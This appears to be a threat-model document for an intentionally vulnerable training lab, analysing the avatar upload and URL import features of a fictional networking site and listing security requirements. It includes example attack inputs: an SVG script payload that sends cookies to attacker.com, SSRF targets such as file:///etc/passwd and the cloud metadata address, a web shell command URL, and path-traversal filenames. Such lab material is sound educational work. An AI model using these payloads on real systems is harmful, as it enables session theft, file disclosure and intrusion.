# Scenario & Threat Model

## Application Overview

**Application Name:** SecureShare  
**Purpose:** Professional networking and collaboration platform  
**Target Feature:** Avatar/Profile Picture Upload System

SecureShare is a business networking platform similar to LinkedIn where professionals create profiles, connect with colleagues, and share content. A core feature is the ability to upload a profile picture (avatar) to personalize accounts and increase trust within the professional community.

## Business Context

The avatar upload feature is critical for:
- **User Identity:** Visual identification in feeds and messages
- **Trust Building:** Real photos increase perceived legitimacy
- **Engagement:** Profiles with photos get 40% more views
- **Branding:** Company logo uploads for business accounts

The feature is accessible to:
- Authenticated users (primary use case)
- Anonymous trial users (demo mode - intentionally insecure for this lab)
- API integration partners (mobile apps)

## Threat Model

### 1. Assets at Risk

**Primary Assets:**
- **Sensitive Data:** Application flag file (`/data/secret.flag`)
- **User Data:** Profile information, avatars, credentials stored in database
- **System Resources:** Server CPU, memory, disk storage
- **Server Integrity:** Operating system files, application code
- **Internal Network:** Access to backend services, databases, admin panels

**Business Impact:**
- Data breach → Regulatory fines (GDPR, CCPA)
- Service disruption → Revenue loss ($10K/hour)
- Reputation damage → User attrition
- Legal liability → Class action lawsuits

### 2. Attacker Profile

**Who is the Attacker?**

**Attacker Type 1: External Script Kiddie**
- **Skill Level:** Low to Medium
- **Motivation:** Challenge, bragging rights, learning
- **Resources:** Public exploit tools, automated scanners
- **Access:** Unauthenticated access to public endpoints
- **Goal:** Capture the flag, deface website, gain notoriety

**Attacker Type 2: Malicious Insider**
- **Skill Level:** Medium
- **Motivation:** Financial gain, revenge, corporate espionage
- **Resources:** Valid credentials, internal network access
- **Access:** Authenticated user account
- **Goal:** Exfiltrate user database, steal intellectual property

**Attacker Type 3: Advanced Persistent Threat (APT)**
- **Skill Level:** High
- **Motivation:** Espionage, surveillance, supply chain attack
- **Resources:** Custom exploits, zero-days, social engineering
- **Access:** May have foothold via phishing or other vector
- **Goal:** Establish persistence, pivot to internal network, lateral movement

### 3. Attack Surface

**Entry Points:**
1. **File Upload Endpoint** (`POST /api/upload/vulnerable`)
   - Accepts multipart/form-data
   - Parameters: `file`, `username`
   - No authentication required (demo mode)

2. **URL Import Endpoint** (`POST /api/import/vulnerable`)
   - Accepts JSON payload
   - Parameters: `url`, `username`
   - Vulnerable to SSRF

3. **Debug Information Endpoint** (`GET /api/debug`)
   - Returns system configuration
   - Information disclosure vulnerability

4. **Static File Serving** (`GET /uploads/<filename>`)
   - Direct access to uploaded files
   - No access control

**Network Exposure:**
- Application runs on port 8000
- Accessible from localhost (development)
- In production scenario: internet-facing

### 4. Threat Scenarios

#### Scenario A: Remote Code Execution via Web Shell
**Likelihood:** High  
**Impact:** Critical

1. Attacker uploads malicious PHP/Python file disguised as image
2. File extension filtering is weak or absent
3. File stored in web-accessible directory
4. Attacker accesses `http://victim.com/uploads/shell.php?cmd=whoami`
5. Executes arbitrary commands with web server privileges
6. Installs persistent backdoor
7. Exfiltrates sensitive data or pivots to internal network

**Mitigating Factors (in real world):**
- Web server configuration (disable PHP execution in uploads/)
- File permissions
- WAF/IDS detection

#### Scenario B: Server-Side Request Forgery (SSRF)
**Likelihood:** High  
**Impact:** Critical

1. Attacker discovers URL import feature
2. No URL validation implemented
3. Attacker submits `file:///etc/passwd` or `file:///path/to/flag`
4. Application makes request using server credentials
5. File contents returned to attacker
6. Flag captured or sensitive data exfiltrated

**Variation:**
- Access internal services: `http://localhost:6379` (Redis)
- Cloud metadata: `http://169.254.169.254/latest/meta-data/`
- Internal admin panels: `http://192.168.1.10/admin`

#### Scenario C: Path Traversal + File Overwrite
**Likelihood:** Medium  
**Impact:** High

1. Attacker uploads file with malicious filename: `../../../etc/cron.d/backdoor`
2. Application doesn't sanitize filename
3. File written outside upload directory
4. Attacker overwrites cron job to execute payload
5. Gains persistent access with elevated privileges

**Targets:**
- `/etc/cron.d/` - Scheduled task execution
- `~/.ssh/authorized_keys` - SSH access
- `/var/www/html/index.html` - Website defacement

#### Scenario D: Stored XSS via SVG
**Likelihood:** Medium  
**Impact:** Medium

1. Attacker uploads malicious SVG with embedded JavaScript
2. Application allows SVG as "image"
3. Victim views attacker's profile
4. Browser renders SVG, executes JavaScript
5. Attacker steals session cookies
6. Account takeover

**Payload Example:**
```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('https://attacker.com/steal?cookie='+document.cookie)</script>
</svg>
```

#### Scenario E: Denial of Service
**Likelihood:** High  
**Impact:** Medium

1. Attacker uploads extremely large files (e.g., 10GB)
2. No file size limits enforced
3. Disk space exhausted
4. Application becomes unavailable
5. Business disruption

**Variation:**
- "Zip bomb" - Highly compressed malicious archive
- Billion laughs attack - XML entity expansion

### 5. Attacker Capabilities

**What Can the Attacker Do?**

With vulnerable implementation:
- ✅ Upload arbitrary files (PHP, Python, executable binaries)
- ✅ Read any file on server filesystem (via SSRF)
- ✅ Access internal network services (via SSRF)
- ✅ Write files to arbitrary locations (via path traversal)
- ✅ Enumerate system configuration (via debug endpoint)
- ✅ Perform reconnaissance for further attacks
- ✅ Establish persistence mechanisms
- ⚠️ Execute code (depends on web server config)
- ⚠️ Privilege escalation (depends on system hardening)

**Attack Chain Example:**
```
1. Recon → GET /api/debug → Discover flag path
2. SSRF → POST file:///path/to/flag → Import flag file
3. Exfil → GET /uploads/secret.flag → Capture flag
```

### 6. Attacker Goals

**Primary Objectives:**
1. **Capture the Flag** - Retrieve unique per-instance flag (lab objective)
2. **Data Exfiltration** - Steal user database, credentials, intellectual property
3. **System Compromise** - Gain shell access, install rootkit
4. **Network Pivot** - Use compromised server to attack internal network
5. **Service Disruption** - DoS to harm business operations
6. **Persistence** - Maintain long-term access for future attacks

**Success Criteria (Attacker Perspective):**
- Flag retrieved → Mission accomplished
- Shell access gained → Full compromise
- Internal network accessed → Lateral movement possible

### 7. Trust Boundaries

**What is Trusted vs. Untrusted?**

**Untrusted (Attacker-Controlled):**
- ❌ HTTP request headers (Content-Type, User-Agent, etc.)
- ❌ Form input fields (username, file)
- ❌ Uploaded file content
- ❌ Uploaded file name
- ❌ Uploaded file extension
- ❌ URL parameters
- ❌ JSON request body
- ❌ Client IP address (can be spoofed)

**Trusted (Should Be Controlled):**
- ✅ Server filesystem paths
- ✅ Database queries (parameterized)
- ✅ Server configuration
- ✅ Application code
- ✅ Generated/random filenames (UUID)
- ✅ Internal network communications

**Boundary Violations in Vulnerable Code:**
- User-supplied filename used directly → Path traversal
- User-supplied URL fetched without validation → SSRF
- Content-Type header trusted → Bypass validation
- Files stored in webroot → Direct execution

### 8. Security Requirements

**Functional Security Requirements:**
1. Only image files (JPEG, PNG, GIF) shall be accepted
2. Files shall be validated by both extension AND magic bytes
3. Filenames shall be randomized to prevent conflicts and attacks
4. Files shall be stored outside web-accessible directories
5. URL imports shall only allow HTTPS from public IP addresses
6. Maximum file size shall be enforced (5MB)
7. Maximum image dimensions shall be enforced (4096x4096)
8. Uploaded images shall be re-encoded to strip metadata
9. All uploads shall be logged with timestamp, IP, and result
10. Rate limiting shall prevent abuse (10 uploads per minute per IP)

**Non-Functional Security Requirements:**
- Authentication required for production use
- CSRF protection enabled
- Security headers configured (CSP, X-Content-Type-Options)
- Regular security scanning and penetration testing
- Incident response plan for security breaches

### 9. Risk Assessment

| Vulnerability | Likelihood | Impact | Risk Level | Priority |
|---------------|------------|--------|------------|----------|
| SSRF | High | Critical | **CRITICAL** | P0 |
| Unrestricted Upload | High | Critical | **CRITICAL** | P0 |
| Path Traversal | Medium | High | **HIGH** | P1 |
| No Magic Byte Check | High | High | **HIGH** | P1 |
| Info Disclosure | High | Medium | **MEDIUM** | P2 |
| No Size Limits | Medium | Medium | **MEDIUM** | P2 |
| Files in Webroot | High | High | **HIGH** | P1 |
| No Rate Limiting | Medium | Medium | **MEDIUM** | P2 |

**Overall Risk:** **CRITICAL** - Immediate remediation required

### 10. Conclusion

The avatar upload feature presents a **critical security risk** in its vulnerable implementation. An external unauthenticated attacker can easily exploit multiple vulnerabilities to:
- Read sensitive files (flag capture achieved in <5 minutes)
- Potentially execute arbitrary code
- Access internal network services
- Disrupt service availability

The threat is **realistic and exploitable** with minimal skill, making it a high-priority remediation target. The secure implementation demonstrates that proper security controls can mitigate these risks while preserving functionality.

---

**Document Version:** 1.0  
**Last Updated:** November 16, 2025  
**Classification:** Educational - Intentionally Vulnerable System
